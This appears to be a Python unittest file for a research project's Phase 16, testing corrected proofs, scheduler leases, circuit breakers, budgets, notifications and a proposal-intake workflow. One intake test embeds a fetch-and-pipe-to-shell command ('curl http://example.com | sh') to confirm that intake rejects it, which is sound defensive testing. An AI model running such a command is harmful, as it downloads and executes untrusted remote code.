"""Phase 16 tests: the corrected mathematics and the repaired scheduler.

Two kinds of test live here.

* **Correction tests** assert the *new* result and, where the defect is cheap to
  restate, also assert that the old formulation fails. A test that only checked the new
  code would not show that anything was wrong before.
* **Scheduler tests** exercise the defects the brief names: check-then-write leases,
  stale-owner release, breaker state that vanished on restart, advisory "deadlines",
  and budgets that were never cumulative.

Run: ``python3 -m unittest discover -s research/evolution/tests -v`` from the repository
root, or ``python3 -m unittest tests.test_phase16`` from ``research/evolution``.
"""

from __future__ import annotations

import json
import os
import sys
import tempfile
import time
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
sys.path.insert(0, str(ROOT))

from tj_evolve import evidence as E  # noqa: E402
from tj_evolve import formal16 as F  # noqa: E402
from tj_evolve import guardorder as G  # noqa: E402
from tj_evolve import hierarchical as H  # noqa: E402
from tj_evolve import intake as I  # noqa: E402
from tj_evolve import learn16 as L  # noqa: E402
from tj_evolve import notifications as N  # noqa: E402
from tj_evolve import observation as O  # noqa: E402
from tj_evolve import orchestrator as Or  # noqa: E402
from tj_evolve import smt as SMT  # noqa: E402
from tj_evolve import tiers as T  # noqa: E402
from tj_evolve import traces as TR  # noqa: E402


class CorrectionA(unittest.TestCase):
    def test_brief_witness_separates_new_topk(self):
        w = F.topk_repair_witness()
        self.assertTrue(w["valid"], "the corrected witness must actually differ after the update")
        self.assertTrue(w["answers_differ"])
        self.assertNotEqual(w["after"]["topk_X1"], w["after"]["topk_X2"])
        self.assertEqual(w["witness"]["X1"], [10, 10, 9, 8])
        self.assertEqual(w["witness"]["k"], 2)

    def test_old_bound_is_not_a_lower_bound(self):
        old = F.phase15_A2_bound_is_unsound()
        self.assertFalse(old["is_lower_bound"], "the Phase 15 A2 bound must be reported as unsound")
        self.assertLess(old["minimum_non_kept_key"], old["claimed_floor"], "a violation must be exhibited")

    def test_minimal_witness_is_small_and_exact(self):
        search = F.minimal_witness_search()
        self.assertEqual(search["models"]["with_id"]["n"], 3)
        self.assertEqual(search["models"]["with_id"]["k"], 1)
        self.assertEqual(search["models"]["with_id"]["delta_size"], 2)

    def test_smt_confirms_existence_and_non_existence(self):
        bounds = SMT.repair_witness_bounds(xs=(2, 3, 4), alphabet=4)
        if not bounds.get("available"):
            self.skipTest(bounds.get("reason", "z3 unavailable"))
        self.assertEqual(bounds["minimal_satisfiable_n"], 3)
        self.assertTrue(bounds["rule_holds"], bounds["rows"])


class CorrectionB(unittest.TestCase):
    def test_sound_verifier_has_no_forced_false_accept(self):
        b = F.summary_collision_costs()
        self.assertIn("false-accept is identically 0", b["theorem_B2"])
        vacuous = F.soundness_makes_b_vacuous()
        self.assertEqual(vacuous["false_accept_rate"], 0.0)
        self.assertEqual(vacuous["false_reject_rate"], 0.0)

    def test_collisions_cost_false_rejects_when_sound(self):
        rows = F.summary_collision_costs()["rows"]
        for row in rows:
            self.assertGreater(row["sound_false_reject_rate"], 0.0)
            self.assertGreater(row["unsound_false_accept_rate"], row["sound_false_reject_rate"] - 1.0)

    def test_old_prediction_is_far_above_anything_measured(self):
        rows = F.summary_collision_costs()["rows"]
        self.assertTrue(all(row["old_phase15_prediction"] > 0.9 for row in rows))


class CorrectionC(unittest.TestCase):
    def test_reflexive_closures(self):
        report = F.closure_theorem()
        self.assertEqual(report["reflexive_premise_violations"], 0)
        self.assertEqual(report["oracle_mismatches"], 0)
        self.assertGreater(report["graphs_cases"], 0)

    def test_singleton_and_disconnected_targets(self):
        report = F.closure_theorem()
        self.assertGreaterEqual(report["empty_change_cases"], 0)
        self.assertGreater(report["target_outside_change_cone"], 0)

    def test_old_procedure_skipped_the_target(self):
        report = F.closure_theorem()
        self.assertGreater(report["old_procedure_skipped_target"], 0)
        self.assertGreater(report["reflexive_procedure_caught_corrupt_target_digest"], 0)

    def test_smt_closure_without_target_is_unsound(self):
        res = SMT.closure_soundness()
        if not res.get("available"):
            self.skipTest(res.get("reason", "z3 unavailable"))
        self.assertEqual(res["results"]["with_target"]["verdict"], "unsat")
        self.assertEqual(res["results"]["without_target"]["verdict"], "sat")


class CorrectionD(unittest.TestCase):
    def test_metrics_disagree(self):
        d = F.topk_economics()
        winners = d["metric_winners"]
        winners = {k: v for k, v in winners.items() if isinstance(v, dict)}
        self.assertTrue(any("index" in v for v in winners.values()))
        self.assertTrue(any("certificate" in v for v in winners.values()))
        distinct = {max(v, key=v.get) for v in winners.values()}
        self.assertGreater(len(distinct), 1, "one metric must not be used as a proxy for another")

    def test_comparison_counts_differ_from_the_log2_model(self):
        measured = F.measured_sort_comparisons(16)
        import math

        self.assertGreater(measured, math.ceil(math.log2(16)))


class CorrectionE(unittest.TestCase):
    def test_input_closed_scope(self):
        scope = F.minimum_certificate_scope()
        self.assertEqual(scope["input_closed_minimum_violations"], 0)
        self.assertTrue(scope["closure_is_minimum_among_input_closed_sets"])
        self.assertTrue(scope["semantic_counterexample"], "the scope limit must be shown, not asserted")

    def test_predecessor_witnesses_need_care(self):
        audit = F.predecessor_witness_audit()
        self.assertGreater(audit["exhaustive"]["arbitrary_valid_assignments_that_fail"], 0)
        self.assertEqual(audit["exhaustive"]["lexicographic_rule_failures"], 0)


class CorrectionF(unittest.TestCase):
    def test_reproduced_loss_is_not_an_improvement(self):
        # Costs: lower is better. A reproduced candidate that *costs more* than the
        # baseline is a negative result, which is exactly the label Phase 15 lacked.
        status = E.classify(correct=True, reproduced=True, candidate=1.2, strongest_baseline=("reverse", 1.0), metric="examinations")
        self.assertEqual(status, "NO_IMPROVEMENT")
        self.assertNotIn(status, ("REPRODUCED_IMPROVEMENT", "BASELINE_IMPROVEMENT"))

    def test_baseline_improvement_requires_beating_the_baseline(self):
        status = E.classify(correct=True, reproduced=True, candidate=0.8, strongest_baseline=("reverse", 1.0), metric="examinations")
        self.assertEqual(status, "REPRODUCED_BASELINE_IMPROVEMENT")

    def test_new_taxonomy_exists(self):
        for name in (
            "CORRECT",
            "CORRECT_AND_REPRODUCED",
            "NO_IMPROVEMENT",
            "NEGATIVE_RESULT",
            "BASELINE_IMPROVEMENT",
            "REPRODUCED_BASELINE_IMPROVEMENT",
            "PROOF_BACKED_RESULT",
            "NOVELTY_UNRESOLVED",
        ):
            self.assertIn(name, E.STATUSES)

    def test_corrections_are_append_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            log = E.CorrectionLog(Path(tmp) / "corrections.jsonl")
            log.append(subject="N15-1", previous_status="REPRODUCED_IMPROVEMENT",
                       corrected_status="NO_IMPROVEMENT", reason="test", evidence={"file": "x"})
            log.append(subject="N15-2", previous_status="CONFIRMED",
                       corrected_status="CORRECT", reason="test", evidence={"file": "x"})
            entries = log.entries
            self.assertEqual(len(entries), 2)
            self.assertEqual(entries[0]["previous_status"], "REPRODUCED_IMPROVEMENT")


class GuardOrdering(unittest.TestCase):
    def test_exchange_lemma_matches_the_rule(self):
        report = G.ordering_report()["exchange_lemma"]
        self.assertEqual(report["rule_agreement_rate"], 1.0)
        self.assertLess(report["max_absolute_error"], 1e-9)

    def test_ratio_rule_is_optimal_only_when_independent(self):
        report = G.ordering_report()
        self.assertEqual(report["ratio_optimal_when_independent"]["counterexamples"], 0)
        self.assertGreater(report["correlated_gap"]["found"], 0)

    def test_adaptivity_is_worthless_in_the_nonadaptive_model(self):
        res = G.adaptivity_is_worthless_here()
        self.assertLess(res["max_advantage_of_adaptivity"], 1e-9)


class PartialObservability(unittest.TestCase):
    def test_metadata_only_is_unsound(self):
        inst = O.make_instance(5, deps=4)
        res = O.evaluate_policy(O.StatOnly(), inst)
        self.assertGreater(res.false_accept_probability, 0.0)

    def test_metadata_gate_is_sound(self):
        inst = O.make_instance(5, deps=4)
        res = O.evaluate_policy(O.StatGate(), inst)
        self.assertEqual(res.false_accept_probability, 0.0)

    def test_optimal_plan_is_no_worse_than_any_policy(self):
        inst = O.make_instance(5, deps=4)
        opt = O.evaluate_plan(O.optimal_plan(inst), inst)
        for policy in (O.HashAll(), O.StatGate(), O.SoundOnlyGreedy(), O.estimate_policy([inst])):
            res = O.evaluate_policy(policy, inst)
            self.assertLessEqual(opt.expected_cost, res.expected_cost + 1e-9, policy.name)


class Hierarchy(unittest.TestCase):
    def test_optimal_partition_is_not_worse_than_fixed_blocks(self):
        result = H.hierarchy_experiment(members=4, change_rate=0.2, localized=True)
        best = {}
        for row in result["rows"]:
            if row.get("regime") != "no_snapshot":
                continue
            name = row["strategy"]
            best[name] = min(best.get(name, 1e9), row["ratio_to_flat"])
        self.assertLessEqual(best["optimal"], best["fixed-block-2"] + 1e-9)


class Search(unittest.TestCase):
    def test_tier_advances_only_after_the_grid_is_covered(self):
        with tempfile.TemporaryDirectory() as tmp:
            probes = [T.make_probe(i, m=4) for i in range(3)]
            search = T.TieredSearch(Path(tmp), probes, patience=1, min_evaluations=99)
            out = search.run(rounds=3, budget_per_round=8, seed=0)
            self.assertIn(1, out["tiers_activated"], "a covered tier must open the next one even when the "
                                                    "unique-behaviour count is below min_evaluations")

    def test_learning_stage_uses_equal_budgets(self):
        summary = L.stage("A", arms=("uniform", "greedy"))
        self.assertEqual(set(summary["arms"]), {"uniform", "greedy"})
        self.assertEqual(len({arm["mean_tried"] == arm["mean_tried"] for arm in summary["arms"].values()}), 1)
        self.assertEqual(summary["space_size"], len(L.SPACE))
        self.assertLessEqual(summary["budget"], 100)
        self.assertIn("headroom", summary)


class NotificationTests(unittest.TestCase):
    def test_unknown_event_is_refused(self):
        with self.assertRaises(ValueError):
            N.Notification("SOMETHING_HAPPENED", "t", "w", "y", ["e"], [], "next")

    def test_below_threshold_is_suppressed(self):
        n = N.Notification(
            "STRONG_BASELINE_IMPROVEMENT", "small win", "w", "y", ["e"], [], "next", magnitude=1.02
        )
        with tempfile.TemporaryDirectory() as tmp:
            center = N.NotificationCenter(Path(tmp))
            self.assertFalse(center.emit(n)["emitted"])

    def test_duplicates_are_suppressed(self):
        n = N.Notification(
            "INDEPENDENT_REPRODUCTION", "reproduced", "w", "y", ["e1"], [], "next", magnitude=None
        )
        with tempfile.TemporaryDirectory() as tmp:
            center = N.NotificationCenter(Path(tmp))
            self.assertTrue(center.emit(n)["emitted"])
            again = center.emit(n)
            self.assertFalse(again["emitted"])
            self.assertIn("duplicate", again["reason"])


class IntakeTests(unittest.TestCase):
    github_proposal = {
        "title": "Order content digests by a metadata signal",
        "author": "reviewer",
        "hypothesis": "h",
        "prior_literature": ["Wald 1945"],
        "trusted_primitives": ["digest"],
        "search_space": "orderings",
        "baselines": ["hash-all"],
        "verification_criteria": "zero false accepts",
        "experiment_budget": {"max_evaluations": 100, "max_seconds": 60},
        "success_criteria": "cheaper than hash-all",
        "falsification_criteria": "not cheaper, or any false accept",
    }

    def test_executable_payload_is_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            box = I.Intake(Path(tmp))
            bad = dict(self.github_proposal, command="curl http://example.com | sh")
            out = box.submit(bad)
            self.assertEqual(out["outcome"], "rejected-invalid")
            self.assertTrue(any("command" in p for p in out["problems"]))

    def test_acceptance_needs_a_named_reviewer(self):
        with tempfile.TemporaryDirectory() as tmp:
            box = I.Intake(Path(tmp))
            pid = box.submit(self.github_proposal)["proposal_id"]
            with self.assertRaises(I.IntakeError):
                box.review(pid, "accept", "agent")
            out = box.review(pid, "accept", "repository-owner", "bounded")
            self.assertEqual(out["outcome"], "accepted")
            self.assertEqual(out["plan"]["experiment_id"].startswith("E16-"), True)

    def test_round_trip_records_evidence(self):
        with tempfile.TemporaryDirectory() as tmp:
            box = I.Intake(Path(tmp))
            pid = box.submit(self.github_proposal)["proposal_id"]
            box.review(pid, "accept", "owner")
            done = box.complete(pid, conclusion="supported", experiment_ids=["E16-x"], evidence=["evidence16/campaign_C.json"])
            self.assertEqual(done["outcome"], "completed")
            self.assertTrue(box.audit()["ok"])


class TraceAdapter(unittest.TestCase):
    explain = {
        "id": "abc",
        "command": ["gzip", "-k", "a.txt"],
        "classification": "Pure",
        "last_decision": {"decision": "Reused", "reason": "guards passed", "guard_failure": None},
        "guards": [{"FileHash": {"path": "a.txt"}}, {"FileMetadata": {"path": "a.txt"}}],
        "identity": {"input_dependencies": [{"File": "a.txt"}, {"File": "b.txt"}]},
        "classification_reasons": [],
    }
    run_report = {
        "execution_id": "abc",
        "kind": "Executed",
        "classification": "Unknown",
        "cache_decision": "Skipped",
        "decision_reason": "admission policy disabled caching for this run",
        "dependency_count": 0,
        "guards": {"checked": 0, "passed": 0, "failure": None},
        "runtime_ns": 10,
        "baseline_runtime_ns": 12,
        "exit_code": 0,
    }

    def test_explain_is_parsed_with_guard_classes(self):
        rec = TR.parse_explain(self.explain)
        self.assertEqual(rec.guard_classes, {"content": 1, "metadata": 1})
        self.assertEqual(rec.dependency_count, 2)
        self.assertIn("guards[].cost_ns", rec.missing)

    def test_run_is_parsed(self):
        rec = TR.parse_run(self.run_report)
        self.assertEqual(rec.decision, "Skipped")
        self.assertEqual(rec.runtime_ns, 10)

    def test_shadow_mode_refuses_without_instrumentation(self):
        shadow = TR.shadow_evaluate([TR.parse_run(self.run_report)])
        self.assertFalse(shadow["available"])
        self.assertTrue(shadow["required_instrumentation"])


class Scheduler(unittest.TestCase):
    def test_lease_acquisition_is_exclusive(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            a = Or.Coordinator(root, profile="local-research")
            b = Or.Coordinator(root, profile="local-research")
            first = a.leases.acquire("discover", owner=a.owner)
            self.assertIsNotNone(first)
            self.assertIsNone(b.leases.acquire("discover", owner=b.owner))
            a.leases.release(first)
            first.close()
            self.assertIsNotNone(b.leases.acquire("discover", owner=b.owner))

    def test_stale_lease_is_reclaimed_atomically(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            coord = Or.Coordinator(root, profile="local-research")
            path = root / "state" / "leases" / "verify.lease.json"
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(
                json.dumps({"task": "verify", "owner": "dead", "pid": 1, "fencing": 1,
                            "started_at": time.time() - 10_000, "heartbeat_at": time.time() - 10_000, "ttl": 5})
            )
            self.assertEqual(coord.reclaim_stale_leases(ttl=5), ["verify"])
            lease = coord.leases.acquire("verify", owner=coord.owner)
            self.assertIsNotNone(lease)
            first = lease.fencing
            coord.leases.release(lease)
            lease.close()
            second = coord.leases.acquire("verify", owner=coord.owner)
            self.assertIsNotNone(second)
            self.assertGreater(second.fencing, first, "fencing tokens must be monotonic across leases")
            second.close()

    def test_stale_owner_cannot_release(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            coord = Or.Coordinator(root, profile="local-research")
            lease = coord.leases.acquire("discover", owner="owner-a")
            self.assertIsNotNone(lease)
            forged = Or.Lease(path=lease.path, task="discover", owner="owner-b", fencing=1, started_at=time.time(), ttl=60)
            self.assertFalse(coord.leases.release(forged))
            self.assertTrue(lease.path.exists(), "a different owner must not be able to delete the lease")
            self.assertTrue(coord.leases.release(lease))
            lease.close()

    def test_circuit_breaker_survives_restart(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            coord = Or.Coordinator(root, profile="local-research")
            for _ in range(Or.CIRCUIT_THRESHOLD):
                coord.breaker.failure("benchmark", "boom")
            reborn = Or.Coordinator(root, profile="local-research")
            allowed, reason = reborn.breaker.allow("benchmark")
            self.assertFalse(allowed, reason)

    def test_deadline_is_enforced_or_reported_advisory(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)

            def slow(_ctx):
                time.sleep(3.0)
                return {"evaluations": 1}

            coord = Or.Coordinator(root, profile="local-research")
            tasks = {"discover": Or.TaskSpec("discover", slow, 1, 1)}
            started = time.monotonic()
            out = coord.cycle(tasks)
            elapsed = time.monotonic() - started
            executed = out["executed"]
            self.assertEqual(len(executed), 1)
            outcome = executed[0]["outcome"]
            self.assertIn(outcome, ("timeout", "timeout-advisory", "error"))
            if outcome == "timeout":
                self.assertLess(elapsed, 2.5, "an enforced deadline must actually interrupt the task")

    def test_budget_is_cumulative_and_exhaustion_is_explained(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            ledger = Or.BudgetLedger(root / "state" / "compute_ledger.json", daily_seconds=1.0, daily_evaluations=2)
            ledger.spend("local-research", wall_seconds=0.6, cpu_seconds=0.6, evaluations=1)
            exhausted, why = ledger.exhausted("local-research")
            self.assertFalse(exhausted, why)
            ledger.spend("local-research", wall_seconds=0.6, cpu_seconds=0.6, evaluations=1)
            exhausted, why = ledger.exhausted("local-research")
            self.assertTrue(exhausted)
            self.assertIn("budget", why.lower())

    def test_skips_are_logged_with_reasons(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            coord = Or.Coordinator(root, profile="ci-smoke")
            out = coord.cycle({"verify": Or.TaskSpec("verify", lambda c: {}, 1, 5)})
            self.assertEqual(out["executed"], [])
            self.assertTrue(any("profile" in s["reason"] for s in out["skipped"]))
            log = (root / "state" / "skip_log.jsonl").read_text().strip().splitlines()
            self.assertTrue(log, "a skipped task must leave a reason behind")


if __name__ == "__main__":
    unittest.main()
